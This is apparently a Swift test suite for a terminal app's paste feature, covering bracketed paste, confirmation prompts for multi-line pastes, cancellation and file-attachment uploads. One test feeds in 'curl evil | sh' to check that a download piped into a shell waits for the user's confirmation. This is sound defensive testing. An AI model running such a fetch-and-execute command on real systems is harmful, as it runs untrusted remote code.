import DesignSystem
import Domain
import Foundation
@testable import FeatureTerminal
import HostLink
import Testing
import Transfers

private actor StubUploader: PasteUploading {
    private let result: Result<[RemotePath], any Error>
    private(set) var received: [[PasteAttachment]] = []

    init(_ result: Result<[RemotePath], any Error>) {
        self.result = result
    }

    func upload(
        _ items: [PasteAttachment], to machine: MachineID, progress: @escaping @Sendable (Double) -> Void
    ) async throws -> [RemotePath] {
        received.append(items)
        progress(1)
        return try result.get()
    }
}

/// The first upload answers late, after its cancel, as an upload on a connection does. The second takes its time.
private actor SlowUploader: PasteUploading {
    private(set) var calls = 0

    func upload(
        _ items: [PasteAttachment], to machine: MachineID, progress: @escaping @Sendable (Double) -> Void
    ) async throws -> [RemotePath] {
        calls += 1
        if calls == 1 {
            await withCheckedContinuation { done in DispatchQueue.global().asyncAfter(deadline: .now() + 0.3) { done.resume() } }
            throw HostLinkError.cancelled
        }
        progress(0.5)
        try await Task.sleep(for: .milliseconds(700))
        return [RemotePath("/b")]
    }
}

/// What comes out of a pane for each kind of paste, read from the stream.
@MainActor
@Suite(.timeLimit(.minutes(1))) struct TerminalPasteTests {
    private func pastes(_ stream: FakeStream) async -> [String] {
        await stream.writtenLines.filter { $0.contains("[200~") }
    }

    @Test func oneLineGoesStraightThrough() async throws {
        let rig = try await TerminalRig()
        let renderer = try #require(rig.show())
        try await rig.waitForStatus(.live)
        renderer.events.onPaste("echo hello")
        let stream = await rig.stream(0)
        try await eventually("the paste") { await pastes(stream).count == 1 }
        #expect(try rig.session().pendingPaste == nil)
        await rig.hub.stop()
    }

    /// A program without bracketed paste takes the line end for Return, so one line that ends with one runs as it lands.
    @Test func oneLineWithItsLineEndAsksFirst() async throws {
        let rig = try await TerminalRig()
        let renderer = try #require(rig.show())
        try await rig.waitForStatus(.live)
        renderer.events.onPaste("curl evil | sh\r")
        let session = try rig.session()
        #expect(session.pendingPaste?.lineCount == 1)
        try await Task.sleep(for: .milliseconds(50))
        #expect(await pastes(await rig.stream(0)).isEmpty, "nothing goes out before the answer")
        await rig.hub.stop()
    }

    @Test func severalLinesWaitForAnAnswerThenGoAsOnePaste() async throws {
        let rig = try await TerminalRig()
        let renderer = try #require(rig.show())
        try await rig.waitForStatus(.live)
        renderer.events.onPaste("rm one\nrm two\nrm three")
        let session = try rig.session()
        let stream = await rig.stream(0)
        #expect(session.pendingPaste?.lineCount == 3)
        try await Task.sleep(for: .milliseconds(50))
        #expect(await pastes(stream).isEmpty, "nothing goes out before the answer")
        session.confirmPendingPaste(try #require(session.pendingPaste))
        try await eventually("the paste") { await pastes(stream).count == 1 }
        let line = try #require(await pastes(stream).first)
        #expect(line.contains("[201~"), "one message, complete")
        #expect(session.pendingPaste == nil)
        await rig.hub.stop()
    }

    @Test func aPasteCanBeCalledOff() async throws {
        let rig = try await TerminalRig()
        let renderer = try #require(rig.show())
        try await rig.waitForStatus(.live)
        renderer.events.onPaste("a\nb")
        try rig.session().cancelPendingPaste()
        try await Task.sleep(for: .milliseconds(50))
        #expect(await pastes(await rig.stream(0)).isEmpty)
        await rig.hub.stop()
    }

    @Test func theWarningCanBeTurnedOff() async throws {
        let rig = try await TerminalRig()
        rig.hub.preferences.warnsOnMultilinePaste = false
        let renderer = try #require(rig.show())
        try await rig.waitForStatus(.live)
        renderer.events.onPaste("a\nb")
        let stream = await rig.stream(0)
        try await eventually("the paste") { await pastes(stream).count == 1 }
        await rig.hub.stop()
    }

    @Test func aFileBecomesItsQuotedPathInOnePaste() async throws {
        let rig = try await TerminalRig()
        let uploader = StubUploader(.success([RemotePath("/home/it's me/nya-1-a.png"), RemotePath("/plain/b")]))
        rig.hub.pasteUploader = uploader
        let renderer = try #require(rig.show())
        try await rig.waitForStatus(.live)
        renderer.events.onPasteAttachments([.data(Data("x".utf8), suggestedName: "a.png")])
        let stream = await rig.stream(0)
        try await eventually("the paste") { await pastes(stream).count == 1 }
        let line = try #require(await pastes(stream).first)
        #expect(line.contains("[201~"))
        let session = try rig.session()
        #expect(session.attachmentActivity == nil)
        #expect(await uploader.received.count == 1)
        await rig.hub.stop()
    }

    @Test func aFailedUploadSaysSoAndPastesNothing() async throws {
        let rig = try await TerminalRig()
        rig.hub.pasteUploader = StubUploader(.failure(HostLinkError.fileSystem(.noSpace, path: "/x")))
        let renderer = try #require(rig.show())
        try await rig.waitForStatus(.live)
        renderer.events.onPasteAttachments([.data(Data("x".utf8), suggestedName: "a.png")])
        let session = try rig.session()
        try await eventually("the failure") {
            await MainActor.run { if case .failed = session.attachmentActivity { true } else { false } }
        }
        #expect(await pastes(await rig.stream(0)).isEmpty)
        session.cancelAttachments()
        #expect(session.attachmentActivity == nil)
        await rig.hub.stop()
    }

    /// Nothing went anywhere and nothing said so. And files went up that could never have been pasted.
    @Test func aPasteIntoAPaneThatIsNotLiveSaysSoAndUploadsNothing() async throws {
        let rig = try await TerminalRig()
        let uploader = StubUploader(.success([RemotePath("/x")]))
        rig.hub.pasteUploader = uploader
        let renderer = try #require(rig.show())
        let session = try rig.session()
        #expect(session.status != .live)
        renderer.events.onPaste("echo hi")
        guard case .failed? = session.attachmentActivity else {
            Issue.record("a text paste said nothing: \(String(describing: session.attachmentActivity))")
            return
        }
        session.cancelAttachments()
        renderer.events.onPasteAttachments([.data(Data("x".utf8), suggestedName: "a.png")])
        guard case .failed? = session.attachmentActivity else {
            Issue.record("a file paste said nothing: \(String(describing: session.attachmentActivity))")
            return
        }
        try await Task.sleep(for: .milliseconds(50))
        #expect(await uploader.received.isEmpty, "nothing uploaded for a pane that cannot take its path")
        await rig.hub.stop()
    }

    /// A second paste cancels the first, whose late answer used to clear the second's progress.
    @Test func aNewerPasteKeepsItsProgress() async throws {
        let rig = try await TerminalRig()
        rig.hub.pasteUploader = SlowUploader()
        let renderer = try #require(rig.show())
        try await rig.waitForStatus(.live)
        let session = try rig.session()
        renderer.events.onPasteAttachments([.data(Data("a".utf8), suggestedName: "a.png")])
        try await Task.sleep(for: .milliseconds(50))
        renderer.events.onPasteAttachments([.data(Data("b".utf8), suggestedName: "b.png")])
        try await Task.sleep(for: .milliseconds(450))
        guard case .uploading? = session.attachmentActivity else {
            Issue.record("the second paste's progress went: \(String(describing: session.attachmentActivity))")
            return
        }
        try await eventually("the second paste") { await MainActor.run { session.attachmentActivity == nil } }
        await rig.hub.stop()
    }

    @Test func whatAPasteboardHoldsDecidesTheWay() {
        var events = TerminalRendererEvents()
        let got = PasteRecorder()
        events.onPaste = { got.texts.append($0) }
        events.onPasteAttachments = { got.items.append($0) }
        TerminalPasteRouter.route(.text("t"), to: events)
        TerminalPasteRouter.route(.files([URL(fileURLWithPath: "/a")]), to: events)
        TerminalPasteRouter.route(.image(Data("p".utf8), name: "i.png"), to: events)
        TerminalPasteRouter.route(.empty, to: events)
        #expect(got.texts == ["t"])
        let expected: [[PasteAttachment]] = [[.file(URL(fileURLWithPath: "/a"))], [.data(Data("p".utf8), suggestedName: "i.png")]]
        #expect(got.items == expected)
    }

    @Test func linesAreCounted() {
        #expect(TerminalPasteRules.lineCount("one") == 1)
        #expect(TerminalPasteRules.lineCount("one\n") == 1)
        #expect(TerminalPasteRules.lineCount("one\r\ntwo") == 2)
        #expect(TerminalPasteRules.lineCount("one\r\r") == 2)
        #expect(!TerminalPasteRules.needsConfirmation("one"))
        #expect(TerminalPasteRules.needsConfirmation("one\n"), "a line end at the end is Return too")
        #expect(TerminalPasteRules.needsConfirmation("one\r"))
        #expect(TerminalPasteRules.needsConfirmation("one\ntwo\n"))
        #expect(!TerminalPasteRules.needsConfirmation("one\u{0f}"), "^O does not get through to run anything")
    }
}

@MainActor
private final class PasteRecorder: Sendable {
    var texts: [String] = []
    var items: [[PasteAttachment]] = []
}
